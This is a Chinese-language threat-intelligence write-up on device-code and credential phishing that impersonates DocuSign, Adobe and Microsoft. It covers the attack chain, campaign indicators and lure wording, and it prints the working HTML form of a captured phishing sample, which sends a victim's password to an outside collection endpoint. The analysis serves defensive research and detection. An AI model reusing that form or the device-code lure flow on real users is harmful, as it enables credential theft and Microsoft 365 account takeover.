# [事件] 仿冒DocuSign与Adobe文档查看器叠加OAuth设备码界面钓鱼

* **攻击类型**：密码框诱导与身份认证滥用（OAuth 2.0 设备码钓鱼 Device Code Phishing + 按需实时生成授权码 + 仿冒电子签章/加密 PDF 凭据页 + ATO 账号接管横向跳转）
* **活跃时间与地区**：2026年2月起大规模爆发（EvilTokens 2026年2月在 Telegram 广告推广，Tycoon 2FA 于 2026年2月基础设施受挫后转入设备码 PhaaS；Proofpoint 于 2026年5月13日披露；关联离线 HTML 实样捕获于 2026年7月19日） · 全球多语种企业组织（涵盖英语、西班牙语、德语等，重点针对 Microsoft 365 账号，少量针对 Google 账号） · 2026年4月仅 10 天窗口期内观测到约 7 种外观高度相似的独立设备码钓鱼工具变体
* **涉事软件与样本**：仿冒 **DocuSign**、**Adobe**（`Adobe Security`）、**Microsoft / OneDrive / SharePoint**、企业人力资源（HR 薪资通知）及美国联邦法院（Federal Court of the United States）；活跃钓鱼即服务（PhaaS）套件与威胁簇包括 **EvilTokens**（含付费多账号接管面板 `"Portal Browser"`）、**Tycoon 2FA**、**ODx**（追踪名 Storm-1167 / FlowerStorm，集成 **Kali365** 设备码能力）、**ARTokens**（`panel[.]hewktree[.]net`）、**Wahala** 及 **TA4903**；滥用云端与托管域名包括 Cloudflare Workers（`onedrive-7tu[.]techroboticslabmade-techie-com-s-account[.]workers[.]dev`、`voicemail-59f[.]admin-treyripple-com-s-account[.]workers[.]dev`、`audit-report-9767d3[.]fullerjp09[.]workers.dev`、`7740f766-8d1d-46ad-a6bc-onedrive[.]p-9jluifuu[.]workers[.]dev`）、HubSpot（`hti-245401512[.]hs-sites-na2[.]com`）、`*-endpoint[.]com` 集群（如 `z6e43e5886fe-endpoint[.]com`）、ODx `.de` 集群（如 `stablewebsystems[.]de`、`reliablesupport[.]de` 等）；合法微软授权入口 `https://microsoft.com/devicelogin`。关联在野实样 `Purchase_Order_Invoice_1025.html`（家族 `AdobePDF-HTMLPhish`，SHA-256 `8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385`，大小 134,961 字节；外传接口 `https://smartforms[.]dev/submit/6a5ac8f0c184545ccc22c342`；本地样本总库路径 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AdobePDF-HTMLPhish_8f04100e8545_8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AdobePDF-HTMLPhish_8f04100e85450568.html`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：通过失陷企业邮箱与多元诱饵投递链接、二维码 PDF 或离线 HTML 附件

* **行为序列与强迫交互**：
  1. 攻击者利用前期已接管的企业邮箱（“ATO jumping”账号接管跳转）或仿冒发件身份，向目标企业员工发送包含按钮超链接、超链接文本、内嵌链接的 SharePoint 风格 PDF、含二维码 PDF 附件或离线 HTML 文档附件的邮件。
  2. **典型案例（TA4903，2026年4月）**：威胁行为体 TA4903 自 2026年3月起几乎全面转向设备码钓鱼，在 4 月的行动中冒充企业人力资源联系人发送“薪资通知（salary notifications）”邮件并附带内嵌二维码的 PDF；在另一起 4 月的付款确认邮件及 3 月末冒充美国联邦法院的邮件中，甚至出现正文完全空白、仅附带二维码 PDF 的自动化投递形态。
  3. **关联离线附件变体（实样 `8f04100e`）**：直接投递名为 `Purchase_Order_Invoice_1025.html` 的 135 KB 离线 HTML 采购发票附件，规避网关对远程钓鱼站点的实时抓取。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Proofpoint 披露 TA4903 与多类诱饵主题）】**
> * 冒充人力资源联系人发送“薪资通知（salary notifications）”或付款确认邮件，要求收件人扫描附件 PDF 中的二维码或点击超链接查阅文档。
> * 冒充美国联邦法院（Federal Court of the United States）发送含 PDF 附件的法律文书通知。
> * 在部分 EvilTokens / ODx 语音信箱主题模板中则以 `voicemail-*` 与 `onedrive-*` 命名落地子域诱使点击。

#### 阶段 2：经 Cloudflare Workers 过滤后渲染仿冒 DocuSign/Adobe 或文档锁定着陆页

* **行为序列与强迫交互**：
  1. 受害者点击邮件链接或扫描 PDF 二维码后，首先经由 Cloudflare Workers 域名跳转至定制过滤页（custom filtering page），通过反分析与环境筛选后，才会呈现由大语言模型（“vibe coding”）批量生成的仿冒落地页，主题涵盖 Microsoft、Adobe、DocuSign 与 SharePoint。
  2. 与早期提前在邮件里写死代码、15 分钟即失效的做法不同，现代设备码钓鱼采用**按需实时生成（on-demand code generation）**：仅当受害者真正打开落地页时，后台服务端才即时向微软 API 请求生成唯一的 `user_code` 展示在页面方框中，彻底消除了收件延迟导致代码过期的瓶颈。
  3. **ARTokens 变体**：先在落地页要求受害者输入自己的企业邮箱地址，随后再跳转至设备码页面提取专属代码。
  4. **关联离线 HTML 实样（`Purchase_Order_Invoice_1025.html`，SHA-256 `8f04100e`）**：在浏览器脱机打开后直接呈现仿冒微软登录卡片样式的 `Adobe Security` 文档解密界面，并将受害者邮箱 `gri@irbre.com` 设为只读不可修改（`<input readonly>`），制造已通过企业身份核验的既成事实。
* **真实诱骗原话 / 界面文案**：

> **【离线 HTML 实样页面文案（SHA-256 `8f04100e` 源码与脱机渲染直出）】**
> * 页面标题：`"Adobe Security"`
> * 预填只读账号：`gri@irbre.com`
> * 引导标题与提示：`"Enter password"` / `"This is a secured Document🔒. Login to Access Document!"`（这是一份受保护的文档🔒，请登录以访问文档！）
> * 诱导文件链接与按钮：`"Scanned Document02901.pdf"`、`"Download"` 按钮、`"Password is Required"`（必须输入密码）校验提示、页脚 `"Terms of use"` / `"Privacy & cookies"`

![阶段 2 实景（本机实拍，SHA-256 前缀 8f04100e8545）：脱机打开 Purchase_Order_Invoice_1025.html 呈现的 Adobe Security 锁定文档登录卡片，预填只读邮箱 gri@irbre.com 并要求输入密码下载 Scanned Document02901.pdf](../../assets/samples/web/8f04100e8545_offline_browser.png)

#### 阶段 3：诱导复制设备码跳转 `microsoft.com/devicelogin` 完成官方授权（或提交文档密码）

* **行为序列与强迫交互**：
  1. 在 OAuth 设备码钓鱼落地页上，界面展示一串高亮方框内的动态“签署代码（signing code）”或设备代码，以及详细的复制与登录引导步骤，并附带一个指向**真实微软官方设备认证页面 `https://microsoft.com/devicelogin`** 的超链接按钮。
  2. 由于受害者最终输入代码的页面域名是千真万确的官方 `microsoft.com/devicelogin`，传统的“核对登录框 URL 是否为微软官方域名”防御习惯在此完全失效。受害者点击按钮并在微软官方页面登录自己的 M365 账号（包括自行通过 MFA 验证）并粘贴输入该设备码，即在无意间授权了攻击者控制的恶意 OAuth 应用。
  3. 在同类离线凭据表单变体（实样 `8f04100e`）中，受害者输入邮箱密码点击蓝色 `Download` 按钮后，表单直接将数据 POST 提交至第三方表单收集接口 `https://smartforms[.]dev/submit/6a5ac8f0c184545ccc22c342`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Proofpoint 披露 TA4903 及多款设备码钓鱼落地页引导）】**
> * 落地页展示一个攻击者生成的“签署代码（`"signing code"`）”或设备代码方框，指示用户复制该代码并点击超链接按钮前往企业邮箱登录入口（`https://microsoft.com/devicelogin`），在身份验证流程中填入该代码以完成文档查看或电子签署授权。

#### 阶段 4：后台轮询捕获 OAuth 令牌、自动化接管邮箱与规模化 BEC 扩散

* **行为序列与强迫交互**：
  1. 一旦受害者在微软官方页面输入设备码完成授权，攻击者后台服务（如 EvilTokens / Wahala 轮询接口）立即换取到该用户的 OAuth 访问令牌（Access Token）与刷新令牌（Refresh Token），直接绕过密码与 MFA 接管整个 Microsoft 365 账户及关联的 OneDrive、SharePoint 等数据服务。
  2. 借助 EvilTokens 向代理商提供的付费面板 `"Portal Browser"` 等工具，攻击者可在一个界面内同时接入并自动化管理大量已失陷的 M365 企业邮箱，规模化实施商业电子邮件诈骗（BEC）、窃取机密数据、向内部与往来客户继续发起新一轮 “ATO jumping” 钓鱼，甚至作为初始入口推进至内网横向移动与勒索软件部署。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **关联离线 HTML 文档密码框实样逆向实证（`Purchase_Order_Invoice_1025.html`，SHA-256 `8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385`）**：
  * **双品牌混用与外观拟真**：文档 `<title>` 伪装为 `Adobe Security`，`<link id="favicon">` 却直接外链微软官方登录图标 `https://logincdn.msauth.net/16.000.28799.4/images/favicon.ico`，并在页内嵌入微软四色方块 SVG 路径与 Bootstrap 3.3.7 样式、外链背景图 `https://i.ibb.co/RZ844CK/n-FD0-VULvjbv.png` 及图床图片 `https://i.imgur.com/9nWspyv.png`。
  * **只读邮箱锁死与第三方表单外传**：表单将目标邮箱 `gri@irbre.com` 锁定为无边框只读输入框，配合自定义空值校验与明确指向 `Scanned Document02901.pdf` 的假附件链接，最终将口令提交至合法表单托管服务 `smartforms.dev`：
  ```html
  <form id="pass-form2" class="pass-form2" method="post" action="https://smartforms.dev/submit/6a5ac8f0c184545ccc22c342">
      <input style="margin-top: 18px; border:none;" readonly name="email" value="gri@irbre.com"></input>
      <h3 class="auth__title">Enter password</h3>
      <div style="color:#0067b8;">This is a secured Document🔒. Login to Access Document!</div>
      <br>
      <div class="form-group">
          <input type="password" required name="password" class="form-control custom-input has-error" placeholder="Password" aria-label="Password" autofocus="true" oninvalid="this.setCustomValidity('Password is Required')" oninput="this.setCustomValidity('')">
      </div>
      <div class="form-group" style="font-size: 13px; line-height: 20px;">
          <a href="">Scanned Document02901.pdf</a>
      </div>
      <div class="text-right">
          <button class="btn btn-primary btn-custom" type="submit" name="submit">Download</button>
      </div>
  </form>
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Proofpoint: Device Code Phishing Evolution (DocuSign/Adobe Lures)](https://www.proofpoint.com/us/blog/threat-insight/device-code-phishing-evolution-identity-takeover)
* **真实下载样本**：
  * MalwareBazaar 归档：[8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385](https://bazaar.abuse.ch/sample/8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385/)
  * 完整 SHA-256：`8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AdobePDF-HTMLPhish_8f04100e8545_8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AdobePDF-HTMLPhish_8f04100e85450568.html`
  * 本地语料解包路径：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\8f04100e85450568\8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385.html`
